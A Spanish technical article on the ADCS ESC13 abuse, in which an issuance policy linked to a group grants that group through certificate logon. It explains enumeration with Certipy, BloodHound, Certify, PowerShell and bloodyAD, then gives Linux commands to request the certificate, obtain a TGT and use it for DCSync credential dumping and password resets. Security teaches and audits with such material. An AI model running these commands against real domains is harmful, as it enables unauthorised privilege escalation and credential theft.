---
title: "ADCS ESC13: políticas de emisión vinculadas a grupos"
date: 2026-12-01T18:30:00+01:00
description: "ESC13 en ADCS: en qué consiste, cómo se identifica en un dominio, cómo se explota desde Linux y desde Windows, cómo se detecta y un caso de uso completo."
tags: ["Active Directory", "ADCS", "ESC13", "Kerberos", "PKINIT", "certipy", "BloodHound"]
categorias: ["Técnicas"]
toc: true
draft: false
---

**ESC13** es uno de los abusos conocidos del servicio de certificados de Active Directory (ADCS), y permite que una cuenta reciba los permisos de un grupo al que no pertenece. Para conseguirlo, la cuenta pide un certificado de una plantilla mal configurada e inicia sesión con él, y es el propio controlador de dominio el que le añade ese grupo a la sesión. Para reproducirlo hace falta una cuenta del dominio (por pocos privilegios que tenga) y poder llegar por red a dos servidores: el controlador de dominio y la autoridad de certificación (el servidor que emite los certificados, que a veces es la misma máquina).

## Background

ESC13 es el nombre que recibe el uso de una plantilla de certificado cuya política de emisión está vinculada a un grupo. La técnica la publicó por primera vez [Jonas Bülow Knudsen](https://medium.com/@jonasblowknudsen), de [SpecterOps](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/), en 2024, aunque el hallazgo originalmente se le atribuye a [Adam Burford](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc13-authentication-mechanism-assurance-ama). Para entenderla hacen falta dos conceptos menos conocidos que el resto de ADCS, las **políticas de emisión** y **AMA**, que son las dos piezas sobre las que se apoya el abuso.

### Políticas de emisión

Las [**políticas de emisión**](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc771039%28v=ws.10%29), o *Issuance Policy*, son el conjunto de reglas que una autoridad de certificación (CA) aplica al emitir un certificado. El problema es que los certificados de una misma CA no se emiten todos con las mismas garantías, y el servicio que recibe alguno de ellos necesita saber cuál es el grado de confianza que merece la identidad que acredita. Por ejemplo, el certificado de una tarjeta inteligente que se entrega en una reunión presencial con el emisor se emite con [requisitos de seguridad adicionales](https://technet.microsoft.com/en-us/library/cc753139.aspx) respecto a uno que se concede sin ninguna comprobación extra, y la política es lo que le indica al servicio cuál de los dos tiene delante. Windows incluyó [cuatro políticas predefinidas](https://technet.microsoft.com/en-us/library/cc736786%28v=ws.10%29.aspx) (*All Issuance*, *Low Assurance*, *Medium Assurance* y *High Assurance*), de las que *Medium Assurance* sería la del caso de la tarjeta, y permite crear otras propias. Cada una, predefinida o propia, se identificará con un [**identificador de objeto**](https://learn.microsoft.com/es-es/windows/win32/ad/object-identifiers), u *Object Identifier* (OID). El OID es una secuencia numérica del estilo de `1.3.6.1.4.1.311.21.8…`, y es lo que escribe la CA en la extensión `Certificate Policies` (`2.5.29.32`) de cada certificado, según las políticas que definan sus **plantillas**. De ese modo, cualquier servicio ante el que se presente el certificado puede leer ese campo y saber bajo qué política se emitió.

Cada política es además un objeto del directorio (de clase `msPKI-Enterprise-Oid`) que vive en el contenedor `CN=OID,CN=Public Key Services,CN=Services,CN=Configuration` y que guarda el OID junto con el nombre con el que se muestra la política, como `Medium Assurance`.

### Authentication Mechanism Assurance (AMA)

Active Directory es uno de los servicios que leen ese campo del certificado (la extensión `Certificate Policies`), y lo hace a través de [**Authentication Mechanism Assurance**](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/dd378897%28v=ws.10%29) (AMA), con la que el administrador **vincula el OID de una política de emisión a un grupo**. Con ese vínculo, cuando un usuario se autentica con un certificado que contiene ese OID, el DC **añade el grupo a su sesión** aunque la cuenta no figure entre los miembros. Y de hecho no puede figurar, porque el vínculo solo se admite con un [**grupo de seguridad universal**](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups), o *Universal Security Group*, que esté vacío. Que sea de seguridad significa que se le pueden asignar permisos sobre recursos, y que sea universal, que esos permisos valen en cualquier dominio del bosque.

{{< nota >}}
**NOTA**: AMA es una función disponible [desde el nivel funcional de dominio Windows Server 2008 R2](https://technet.microsoft.com/itpro/windows/keep-secure/additional-mitigations)
{{< /nota >}}

Por ejemplo, una organización puede crear un grupo vacío con permisos de administración sobre sus servidores y vincularlo a la política de emisión de los certificados de tarjeta inteligente. Si un administrador inicia sesión con su contraseña, el DC no le añade el grupo y no tiene esos permisos. Si la inicia con el certificado de su tarjeta, el DC lee el OID de la política, le añade el grupo a la sesión y ya puede administrar los servidores. La cuenta es la misma en los dos casos, y **lo único que cambia es el certificado con el que se ha autenticado**.

Ese vínculo es simplemente un atributo del objeto de la política, **`msDS-OIDToGroupLink`**, en el que se escribe el nombre distinguido del grupo. Active Directory comprueba las dos exigencias del grupo (que sea universal y que esté vacío) tanto al escribir el atributo como cada vez que alguien intenta añadir un miembro al grupo.

### Funcionamiento del abuso

Todo lo descrito hasta aquí es el funcionamiento previsto de AMA, que da por hecho que el certificado solo llega a las cuentas que el administrador ha elegido. Esa elección se hace en los **permisos de inscripción** de la plantilla (quién puede pedir certificados de ella), y ese es el punto débil del mecanismo, porque **si la plantilla admite la inscripción de cuentas a las que nadie pensaba dar el grupo, cualquiera de ellas puede pedir el certificado y recibir el grupo igual que una cuenta legítima**.

Fuera de Active Directory pasa algo parecido en los servidores Linux que dejan entrar como administrador a quien presenta un certificado SSH firmado para ese papel, en lugar de mantener una lista de administradores en cada máquina. El sistema funciona mientras esos certificados los reciban solo los administradores, pero si el servicio que los firma acepta por error la petición de cualquier empleado, ese empleado entra como administrador sin que nadie haya tocado su usuario ni sus grupos. ESC13 es esa misma situación, con la plantilla en el papel del servicio que firma y el grupo vinculado en el papel de los permisos de administrador.

![Cadena de objetos de ESC13: la cuenta se inscribe en la plantilla, la plantilla lleva la política de emisión y la política está vinculada al grupo](esc13-cadena.svg)

Paso a paso, la cuenta empieza por **solicitar a la CA un certificado** de la plantilla, y la CA, después de comprobar el permiso de inscripción, copia en la extensión `Certificate Policies` los OID de las políticas de esa plantilla. Con el certificado en la mano, la cuenta **se autentica ante el KDC mediante PKINIT**, y el KDC lee esos OID, busca el objeto de cada uno y, si tiene un grupo vinculado, **añade al PAC del TGT el SID de ese grupo** (y los de los grupos de los que a su vez sea miembro). A partir de ahí, cada ticket de servicio que la cuenta pide con ese TGT lleva los mismos grupos, así que **el servicio la trata como miembro** aunque en el directorio el grupo siga vacío.

![Flujo de ESC13: solicitud del certificado a la CA, autenticación por PKINIT ante el KDC, TGT con el grupo vinculado y acceso al servicio](esc13-flujo.svg)

### Objetos y atributos implicados

En el directorio, todo esto se reduce a tres objetos que se apuntan uno a otro mediante un atributo, y son justo los atributos que después vamos a consultar para identificar la configuración.

| Objeto | Clase y ubicación | Atributo |
|---|---|---|
| Plantilla | Clase `pKICertificateTemplate`, en el contenedor `CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration` | `msPKI-Certificate-Policy`, con los OID de las políticas que aplica |
| Política de emisión | Clase `msPKI-Enterprise-Oid`, en el contenedor `CN=OID,CN=Public Key Services,CN=Services,CN=Configuration` | `msPKI-Cert-Template-OID`, con su propio OID, y `msDS-OIDToGroupLink`, con el grupo vinculado |
| Grupo | Grupo de seguridad universal y sin miembros | `msDS-OIDToGroupLinkBl`, el enlace de vuelta hacia la política |

Las políticas de emisión tienen un segundo uso que queda fuera de ESC13 (una plantilla puede exigir que la solicitud llegue firmada con un certificado que tenga una política determinada, y guarda ese requisito en `msPKI-RA-Policies`), así que conviene no confundir ese atributo con los de la tabla.

## Condiciones necesarias

Con lo anterior ya se puede concretar qué tiene que darse en un dominio para que ESC13 sea posible. Son cinco condiciones y tienen que cumplirse **todas a la vez**, porque cada una corresponde a un eslabón de la cadena y basta con que falle una para que el certificado no se emita o no sirva.

| Condición | Por qué hace falta | Dónde se comprueba |
|---|---|---|
| La cuenta tiene **permiso de inscripción** en la plantilla y en la CA que la publica | Sin él, la CA rechaza la solicitud | Permisos de la plantilla y de la CA |
| La plantilla se emite **sin aprobación de un responsable ni firmas autorizadas** (o con requisitos que la cuenta puede cumplir) | Con aprobación, la solicitud queda a la espera de que una persona la revise | Requisitos de emisión de la plantilla |
| La plantilla incluye un **EKU válido para autenticarse** (`Client Authentication`, `PKINIT Client Authentication`, `Smart Card Logon`, `Any Purpose` o ningún EKU) | Sin él, el certificado no sirve para iniciar sesión | EKU de la plantilla |
| La plantilla lleva una **política de emisión** | Es el dato que la CA copia al certificado | Atributo `msPKI-Certificate-Policy` de la plantilla |
| Esa política está **vinculada a un grupo** | Es lo que hace que el KDC añada el grupo al ticket | Atributo `msDS-OIDToGroupLink` de la política |

A ellas se suman tres condiciones sobre la CA que casi siempre se dan por supuestas: que sea de confianza para la autenticación en el dominio, que su cadena de certificados sea de confianza y que tenga la plantilla publicada.

La explotación concede únicamente el grupo vinculado, por lo que el alcance queda limitado al de los permisos que ese grupo tenga (directos o heredados de otros grupos de los que sea miembro). El grupo vinculado puede ser miembro de `Enterprise Admins` en un entorno y limitarse a conceder acceso a un único servidor en otro. Los grupos universales que existen de serie en un dominio son `Enterprise Admins`, `Schema Admins`, `Enterprise Key Admins` y `Enterprise Read-only Domain Controllers`, y lo habitual es que el grupo vinculado sea uno creado para este fin.

La cadena también la podemos construir nosotros si tenemos permiso de escritura sobre una plantilla publicada y sobre el objeto de una política, creando el vínculo con un grupo universal vacío. De serie solo tienen esos permisos `Domain Admins`, `Enterprise Admins` y `SYSTEM`, y la escritura sobre el objeto de la política es suficiente cuando esa política ya está en una plantilla publicada.

## Herramientas

Las herramientas que aparecen en el resto del artículo son las habituales de cualquier auditoría de ADCS, repartidas entre Linux y Windows.

| Herramienta | Plataforma | Uso en este artículo |
|---|---|---|
| [Certipy](https://github.com/ly4k/Certipy) | Linux | Enumerar ADCS, solicitar el certificado y autenticarse con él |
| [BloodHound](https://bloodhound.specterops.io/) | Cualquiera | Representar en un grafo el camino entre la cuenta y el grupo |
| [RustHound-CE](https://github.com/g0h4n/RustHound-CE) | Linux | Recoger los datos del dominio para BloodHound, incluidos los de ADCS |
| [SharpHound](https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags) | Windows | Recoger los datos del dominio para BloodHound, incluidos los de ADCS |
| [Impacket](https://github.com/fortra/impacket) | Linux | Solicitar tickets de Kerberos y utilizar el ticket obtenido |
| [bloodyAD](https://github.com/CravateRouge/bloodyAD) | Linux | Consultar y modificar objetos del directorio por LDAP |
| [Certify](https://github.com/GhostPack/Certify) | Windows | Enumerar ADCS y solicitar el certificado |
| [Rubeus](https://github.com/GhostPack/Rubeus) | Windows | Solicitar el TGT con el certificado |
| Módulo de Active Directory de PowerShell | Windows | Consultar los objetos del directorio |

{{< nota >}}
**NOTA**: Las versiones antiguas de Certipy no detectan ESC13: con la versión 4.8.2 era necesario instalar una [versión modificada](https://github.com/ly4k/Certipy/pull/196). A partir de la versión 5.X.X ya lo incluye.
{{< /nota >}}

### Dominios con NTLM deshabilitado

Casi todos los comandos que siguen admiten dos formas de autenticación, con usuario y contraseña o con un ticket de Kerberos, y por eso aparecen siempre en las dos. La segunda es obligatoria cuando el dominio tiene **NTLM deshabilitado**, y en ese caso lo primero es pedir el TGT de la cuenta con `impacket-getTGT`, que lo guarda en `[USUARIO].ccache` (en el directorio de trabajo). A partir de ahí las herramientas lo leen de la variable de entorno `KRB5CCNAME` cuando se lanzan con su opción de Kerberos, que en casi todas es `-k`.

```bash
impacket-getTGT [DOMINIO]/[USUARIO]:[PASSWORD]
```

## Identificación

Sabiendo qué condiciones tienen que cumplirse, identificar ESC13 es comprobarlas en el dominio que tenemos delante, y la ventaja es que **toda la información está en el directorio y cualquier cuenta autenticada puede leerla** (de serie, los objetos del contenedor `OID` son legibles por cualquiera que se haya autenticado). En la práctica buscamos tres cosas: qué políticas de emisión tienen un grupo en `msDS-OIDToGroupLink`, qué plantillas publicadas llevan el OID de alguna de ellas y quién puede inscribirse en esas plantillas. Las herramientas hacen esas comprobaciones por nosotros, y cada una avisa del resultado a su manera.

| Herramienta | Cómo señala ESC13 |
|---|---|
| Certipy | Campos `Issuance Policies` y `Linked Groups` de la plantilla, y la línea `ESC13` en `[!] Vulnerabilities` |
| BloodHound | Relación `ADCSESC13` entre la cuenta y el grupo |
| Certify | Política y grupo en `Certificate Issuance Policies`, y una línea `ESC13` |
| PowerShell | Atributos `msPKI-Certificate-Policy` y `msDS-OIDToGroupLink` de los objetos |

### Enumeración con Certipy

La vía más rápida es **Certipy**, porque con un solo comando recorre las CA y las plantillas del dominio y marca las que tienen alguna debilidad. Al subcomando `find` le pasamos el usuario y la contraseña (`-u` y `-p`) y la dirección del DC (`-dc-ip`), y con `-vulnerable` y `-stdout` le pedimos que se quede con las plantillas vulnerables y que las muestre por pantalla.

```bash
certipy-ad find -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -vulnerable -stdout
```

Si el dominio no admite contraseña, el mismo comando funciona con el ticket que hemos pedido antes: `-k` sustituye al usuario y la contraseña, y `-target` y `-dc-host` indican el DC por su nombre (Kerberos trabaja con nombres de equipo, por eso hacen falta). En `find` las dos opciones apuntan al DC porque las consultas van contra el directorio, y el servidor de la CA lo localiza Certipy por su cuenta a partir de lo que lee en él.

```bash
KRB5CCNAME=[USUARIO].ccache certipy-ad find -k -target [FQDN_DC] -dc-host [FQDN_DC] -dc-ip [IP_DC] -vulnerable -stdout
```

Lo primero que conviene mirar en la salida es el recuento que Certipy hace antes de listar nada, porque una línea como `Found 1 OID linked to a template` indica que alguna plantilla lleva una política de emisión. Es solo un primer indicio (el recuento incluye también las políticas que no tienen ningún grupo vinculado), y la confirmación está más abajo, donde la plantilla afectada aparece con un bloque como este (reducido a los campos que importan).

```
Template Name                       : SecureAdminsAuthentication
Client Authentication               : True
Issuance Policies                   : 1.3.6.1.4.1.311.21.8.9461292.15123711.803488.2049956.2937985.190.5645796.3103641
Linked Groups                       : CN=SecureAdmins,CN=Users,DC=CORP,DC=LOCAL
Enrollment Rights                   : CORP.LOCAL\Domain Users
[+] User Enrollable Principals      : CORP.LOCAL\Domain Users
[!] Vulnerabilities
  ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=SecureAdmins,CN=Users,DC=CORP,DC=LOCAL'.
```

Cuando el servidor de la CA queda fuera de nuestro alcance, la opción `-dc-only` limita la recogida a lo que hay en el directorio y evita las esperas de los intentos de conexión con la CA. Cada una de las condiciones tiene su campo en ese bloque, de modo que se pueden repasar una a una.

| Condición | Campo de `certipy` | Valor que la cumple |
|---|---|---|
| Permiso de inscripción en la plantilla | `Enrollment Rights` y `User Enrollable Principals` | Un grupo al que pertenece la cuenta, o la propia cuenta |
| Plantilla publicada y habilitada | `Certificate Authorities` y `Enabled` | El nombre de una CA y `True` |
| Sin aprobación ni firmas | `Requires Manager Approval` y `Authorized Signatures Required` | `False` y `0` |
| EKU válido para autenticarse | `Client Authentication` | `True` |
| Política de emisión en la plantilla | `Issuance Policies` | Un OID |
| Política vinculada a un grupo | `Linked Groups` | El nombre distinguido de un grupo |

El campo que más nos interesa es **`User Enrollable Principals`**, porque indica a través de qué grupo puede inscribirse la cuenta con la que hemos lanzado el comando. Hay que tener presente que **Certipy evalúa ESC13 desde el punto de vista de esa cuenta** y solo marca la plantilla cuando la cuenta puede inscribirse en ella, de modo que con una cuenta sin ese permiso (la de un auditor, por ejemplo) `-vulnerable` deja la plantilla fuera aunque la configuración exista. Para revisar un dominio con independencia de la cuenta sirve la opción `-oids`, que añade a la salida las políticas de emisión, cada una con su nombre, las plantillas que la llevan, el grupo vinculado (`Linked Group`) y las cuentas que pueden modificarla.

```bash
certipy-ad find -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -oids -stdout
```

### Enumeración con BloodHound

**BloodHound** llega al mismo resultado por otro camino, ya que en lugar de listar plantillas dibuja el abuso como una relación (`ADCSESC13`) entre la cuenta y el grupo vinculado, lo que resulta más cómodo cuando queremos saber adónde se puede llegar desde una cuenta concreta. Antes hay que recoger los datos del dominio, y aquí importa **con qué colector se hace**, porque BloodHound solo calcula la relación si la recogida incluye los objetos de ADCS (las CA, las plantillas y las políticas de emisión). `bloodhound-ce-python`, que es el colector más habitual desde Linux, no tiene ningún método de recogida para ADCS en el momento de escribir esto, así que con sus datos la relación nunca aparece. El que sí los recoge es `rusthound-ce`, que con usuario y contraseña recibe el dominio en `-d`, la cuenta en `-u` y `-p` y la dirección del DC en `-i`, y empaqueta el resultado con `--zip`.

```bash
rusthound-ce -d [DOMINIO] -u [USUARIO]@[DOMINIO] -p [PASSWORD] -i [IP_DC] --zip
```

Con un ticket de Kerberos, `-k` sustituye a la cuenta y la contraseña, `-f` indica el nombre completo del DC y `--ldaps` hace la conexión sobre LDAPS.

```bash
KRB5CCNAME=[USUARIO].ccache rusthound-ce -d [DOMINIO] -k -f [FQDN_DC] --zip --ldaps
```

Desde un equipo Windows del dominio el colector es SharpHound, cuya recogida completa (`-c All`) incluye el método `CertServices`, que es el que se ocupa de esos objetos.

```powershell
SharpHound.exe -c All
```

Una vez importado el zip, el panel "Outbound Object Control" del nodo de nuestra cuenta lista los objetos sobre los que tiene algún derecho (entre ellos, las plantillas en las que puede inscribirse), y la pestaña "Pathfinding" calcula el camino hasta el grupo vinculado, que pasa por una relación [`ADCSESC13`](https://bloodhound.specterops.io/resources/edges/adcs-esc13). Cuando no partimos de una cuenta concreta y lo que queremos es revisar el dominio entero, estas dos consultas de la pestaña "Cypher" devuelven todas las relaciones `ADCSESC13` y todas las políticas vinculadas a un grupo (BloodHound representa ese vínculo con la relación [`OIDGroupLink`](https://bloodhound.specterops.io/resources/edges/oid-group-link)).

```
MATCH p=()-[:ADCSESC13]->(:Group) RETURN p
MATCH p=(:IssuancePolicy)-[:OIDGroupLink]->(:Group) RETURN p
```

Una ventaja de BloodHound sobre Certipy es que solo dibuja la relación cuando se cumplen **todas** las condiciones, incluidas las de la CA: comprueba que la cuenta puede inscribirse en la CA que publica la plantilla y que esa CA es de confianza para autenticarse en el dominio, dos cosas que Certipy no siempre consigue evaluar.

### Enumeración con Certify

Desde un equipo Windows, el papel de Certipy lo hace **Certify**, cuyo subcomando `enum-templates` se queda con las plantillas habilitadas y vulnerables (`--filter-enabled` y `--filter-vulnerable`) y oculta las entradas de los administradores (`--hide-admins`) para que el resultado sea más fácil de leer.

```powershell
Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins
```

En la salida, las líneas que corresponden a las condiciones son estas, aquí con una plantilla `TemporaryAdmin` vinculada al grupo `TemporaryAdmins`.

```
Certificate Issuance Policies  : Temporary Admin Issuance (linked to group 'CN=TemporaryAdmins,OU=Groups,OU=Corp,DC=corp,DC=local')
Extended Key Usage             : Client Authentication, Encrypting File System, Secure Email
Manager Approval Required      : False
Authorized Signatures Required : 0
ESC13 : The template has client authentication and an issuance policy linked to one or more domain group(s).
```

Esa sintaxis es la de Certify 2, y con la versión 1 los permisos de las plantillas se consultan con `Certify.exe find /showAllPermissions`.

### Enumeración con PowerShell

Cuando no podemos llevar herramientas al equipo, o cuando queremos entender qué están mirando en realidad, los tres objetos se pueden recorrer a mano con `Get-ADObject` y `Get-ADGroup` (dos cmdlets del módulo de Active Directory de PowerShell). Como los dos contenedores cuelgan de la partición de configuración del bosque, lo más cómodo es guardar antes sus rutas en dos variables.

```powershell
$ConfigNC = (Get-ADRootDSE).configurationNamingContext
$TemplateContainer = "CN=Certificate Templates,CN=Public Key Services,CN=Services,$ConfigNC"
$OIDContainer = "CN=OID,CN=Public Key Services,CN=Services,$ConfigNC"
```

El recorrido empieza por las políticas de emisión, que listamos con sus propiedades para ver cuáles tienen un grupo vinculado, porque esas muestran su nombre distinguido en `msDS-OIDToGroupLink`, como en `msDS-OIDToGroupLink : CN=ESC13Group,OU=Groups,OU=Tier0,DC=dumpster,DC=fire`.

```powershell
Get-ADObject -Filter * -SearchBase $OIDContainer -Properties DisplayName,msPKI-Cert-Template-OID,msDS-OIDToGroupLink
```

Con el OID de esa política (está en `msPKI-Cert-Template-OID`) buscamos después qué plantillas lo llevan en su atributo `msPKI-Certificate-Policy`.

```powershell
Get-ADObject -Filter * -SearchBase $TemplateContainer -Properties msPKI-Certificate-Policy
```

De la plantilla que aparezca nos falta saber quién puede inscribirse, y eso está en su descriptor de seguridad: el permiso de inscripción figura como una entrada con `ActiveDirectoryRights : ExtendedRight`, `AccessControlType : Allow` y el `ObjectType` `0e10c968-78fb-11d2-90d4-00c04f79dc55`, y el campo `IdentityReference` dice qué cuenta o qué grupo lo tiene. También conceden la inscripción una entrada `ExtendedRight` con el `ObjectType` a ceros (que equivale a todos los derechos extendidos) y un control total (`GenericAll`).

```powershell
(Get-ADObject "CN=[PLANTILLA],$TemplateContainer" -Properties nTSecurityDescriptor).nTSecurityDescriptor.Access
```

Por último confirmamos que el grupo es universal y que está vacío, que en la salida son los campos `GroupScope : Universal` y `Members : {}`.

```powershell
Get-ADGroup [GRUPO] -Properties Members,MemberOf
```

Para auditar un dominio completo sin hacer este recorrido a mano está [`Check-ADCSESC13.ps1`](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1), el script de auditoría que se publicó junto con la técnica, que se ejecuta sin parámetros en un equipo con el módulo de Active Directory. Avisa de las políticas con un propietario o unos permisos distintos de los predeterminados, de las políticas vinculadas a un grupo y de las plantillas que llevan una de esas políticas, aunque deja sin comprobar quién puede inscribirse en la plantilla (eso hay que revisarlo aparte). Su salida tiene este formato, reducido a las líneas principales.

```
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
[...]
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local
```

La otra opción es [Locksmith](https://github.com/jakehildreth/Locksmith), un módulo de PowerShell que audita ADCS entero y que admite `ESC13` entre los análisis de su parámetro `-Scans` (necesita un equipo unido al dominio con los módulos `ActiveDirectory` y `ServerManager`).

```powershell
Install-Module -Name Locksmith -Scope CurrentUser
Invoke-Locksmith -Scans ESC13
```

### Enumeración por LDAP desde Linux

Esas mismas consultas se pueden hacer desde Linux con `bloodyAD`, cuyo subcomando `get search` recibe una base de búsqueda (`--base`), un filtro LDAP (`--filter`) y la lista de atributos que queremos de vuelta (`--attr`). El filtro **`(msDS-OIDToGroupLink=*)`** sobre el contenedor `OID` es la consulta más corta que existe para esta técnica, porque devuelve directamente las políticas que tienen un grupo vinculado, y funciona igual en cualquier otro cliente LDAP.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get search --base 'CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]' --filter '(msDS-OIDToGroupLink=*)' --attr displayName,msPKI-Cert-Template-OID,msDS-OIDToGroupLink
```

Con `get object` pedimos después los atributos de un objeto concreto, primero las políticas de la plantilla y luego, del grupo, su tipo, sus miembros, sus pertenencias y el enlace de vuelta hacia la política.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get object 'CN=[PLANTILLA],CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]' --attr msPKI-Certificate-Policy
```

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get object [GRUPO] --attr groupType,member,memberOf,msDS-OIDToGroupLinkBl
```

Si el grupo es de seguridad y universal, `groupType` vale `-2147483640` (que es `0x80000008`), porque según la [definición del atributo](https://learn.microsoft.com/en-us/windows/win32/adschema/a-grouptype) `0x80000000` marca el grupo como grupo de seguridad y `0x00000008` como universal. Con un ticket de Kerberos, `-k` sustituye a `-u` y `-p` en los tres comandos.

### Permisos del grupo vinculado

Encontrar la plantilla es solo la mitad del trabajo, porque lo único que vamos a obtener es el grupo y antes de seguir conviene saber **qué nos da ese grupo**. Como no tiene miembros pero sí puede ser miembro de otros grupos (y hereda sus permisos), lo primero es mirar su atributo `memberOf`, que devuelven el `Get-ADGroup` y el `bloodyAD` anteriores: un grupo vinculado que sea miembro de `Enterprise Admins`, por ejemplo, concede el control de todo el bosque.

Sus permisos sobre otros objetos del directorio se ven en BloodHound, en el panel "Outbound Object Control" del nodo del grupo, donde puede aparecer, por ejemplo, un control total (`GenericAll`) sobre otra cuenta.

Lo que una cuenta sin privilegios no puede consultar son los permisos del grupo **dentro de cada equipo** (su pertenencia a los grupos locales de un servidor o sus permisos sobre los servicios), como ocurre con un grupo vinculado que sea administrador local de un controlador de dominio. En ese caso solo queda como indicio el nombre del grupo o de la plantilla, y el alcance real se confirma al utilizar el ticket.

## Explotación desde Linux

Con la plantilla localizada y el grupo valorado, la explotación tiene solo dos pasos, **pedir el certificado** e **iniciar sesión con él**, y Certipy tiene un subcomando para cada uno (`req` y `auth`). Todo lo que hagamos después será ya con el ticket que devuelve el segundo.

### Solicitud del certificado

El certificado se pide con `certipy-ad req`, indicando la CA en `-ca`, la plantilla en `-template` y el servidor de la CA en `-target`.

```bash
certipy-ad req -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -target [FQDN_CA] -ca [NOMBRE_CA] -template [PLANTILLA]
```

Con un ticket de Kerberos, `-k` sustituye de nuevo a `-u` y `-p`, y conviene conocer la opción `-target-ip`, que fija la dirección de la CA cuando su nombre resuelve a una dirección a la que no llegamos.

```bash
KRB5CCNAME=[USUARIO].ccache certipy-ad req -k -target [FQDN_CA] -target-ip [IP_CA] -dc-host [FQDN_DC] -dc-ip [IP_DC] -ca [NOMBRE_CA] -template [PLANTILLA]
```

Si se cumplen las condiciones, **la CA emite el certificado en el momento**, sin esperar ninguna aprobación y a nombre de la cuenta que lo pide, y Certipy lo guarda con su clave privada en un fichero `.pfx`.

```
[*] Requesting certificate via RPC
[*] Request ID is 1
[*] Successfully requested certificate
[*] Certificate object SID is 'S-1-5-21-...-1106'
[*] Saving certificate and private key to 'attacker.pfx'
[*] Wrote certificate and private key to 'attacker.pfx'
```

Cuando la solicitud falla, las causas más habituales son tres. La primera es que Certipy resuelve el nombre de la CA y obtiene una dirección inalcanzable desde nuestro equipo, lo que se arregla con `-target-ip`. La segunda es el tamaño de la clave, porque la plantilla fija un mínimo en `Minimum RSA Key Length` y, si exige más de lo que Certipy genera por defecto, la CA rechaza la solicitud hasta que indicamos el tamaño con `-key-size` (por ejemplo, `-key-size 4096`). La tercera es el correo de la cuenta, ya que si `Certificate Name Flag` lo exige la CA necesita el atributo `mail` y la solicitud falla cuando está vacío.

### Comprobación del certificado

Antes de usarlo podemos comprobar que el certificado lleva lo que esperamos, es decir, el OID de la política en la extensión `Certificate Policies`, que es justo lo que el KDC va a leer. Para verlo separamos el certificado de la clave con `certipy-ad cert` (`-nokey` deja fuera la clave privada y `-out` indica el fichero de salida) y lo volcamos en texto con `openssl x509`, cuya salida tiene que mostrar el mismo OID que Certipy indicaba en `Issuance Policies`.

```bash
certipy-ad cert -pfx [USUARIO].pfx -nokey -out [USUARIO].crt
openssl x509 -in [USUARIO].crt -noout -text | grep -A 2 'Certificate Policies'
```

### Obtención del TGT

El segundo paso es iniciar sesión con el certificado, y de eso se encarga `certipy-ad auth`, que recibe el `.pfx` en `-pfx` y se autentica ante el KDC mediante PKINIT.

```bash
certipy-ad auth -pfx [USUARIO].pfx -dc-ip [IP_DC]
```

El KDC acepta el certificado y Certipy guarda el TGT en un fichero `ccache`. **Ese TGT es el que lleva el SID del grupo vinculado**, de modo que la cuenta sigue siendo la misma pero con las pertenencias efectivas del grupo, y las líneas principales de la salida son estas.

```
[*] Trying to get TGT...
[*] Got TGT
[*] Got hash for 'attacker@corp.local': aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889
```

Certipy recupera además el hash NT de la cuenta, que para ESC13 no aporta nada porque una autenticación con el hash produce una sesión con los grupos reales de la cuenta. El mismo paso se puede hacer con `gettgtpkinit.py`, de [PKINITtools](https://github.com/dirkjanm/PKINITtools), que recibe el `.pfx` en `-cert-pfx` (y su contraseña en `-pfx-pass`, si la tiene) seguido de la cuenta en formato `dominio/usuario` y del fichero `ccache` en el que guarda el TGT; su salida termina con la línea `Saved TGT to file`.

```bash
python gettgtpkinit.py -cert-pfx [USUARIO].pfx -dc-ip [IP_DC] [DOMINIO]/[USUARIO] [USUARIO].ccache
```

### Uso del ticket

A partir de aquí trabajamos con el ticket, que se carga en la variable `KRB5CCNAME` para que cada herramienta lo use con su opción de Kerberos (con `klist` podemos ver qué contiene el fichero).

```bash
export KRB5CCNAME=[USUARIO].ccache
klist
```

Lo que hagamos con él depende por completo de los permisos del grupo vinculado, y estos son los casos más habituales.

| Qué permite el grupo | Cómo se utiliza el ticket |
|---|---|
| Replicar las credenciales del dominio (DCSync) | `impacket-secretsdump` con `-k -no-pass` |
| Control total (`GenericAll`) sobre otra cuenta | `bloodyAD` con `-k`, para cambiarle la contraseña |
| Inscribirse en otra plantilla con más privilegios | `certipy-ad req` con `-k -no-pass` |
| Administrar un servidor o un controlador de dominio | Acceso al recurso `C$` del equipo |
| Abrir sesión por WinRM | `evil-winrm` con `-K` |

Para el DCSync, `-just-dc-user` limita el volcado a una cuenta y `-no-pass` evita que la herramienta pida la contraseña.

```bash
impacket-secretsdump -just-dc-user '[CUENTA]' '[DOMINIO]/[USUARIO]@[FQDN_DC]' -dc-ip [IP_DC] -target-ip [IP_DC] -k -no-pass
```

Con control total sobre otra cuenta, `set password` le cambia la contraseña (la cuenta se indica por su nombre distinguido).

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -k set password '[DN_CUENTA]' '[PASSWORD_NUEVA]'
```

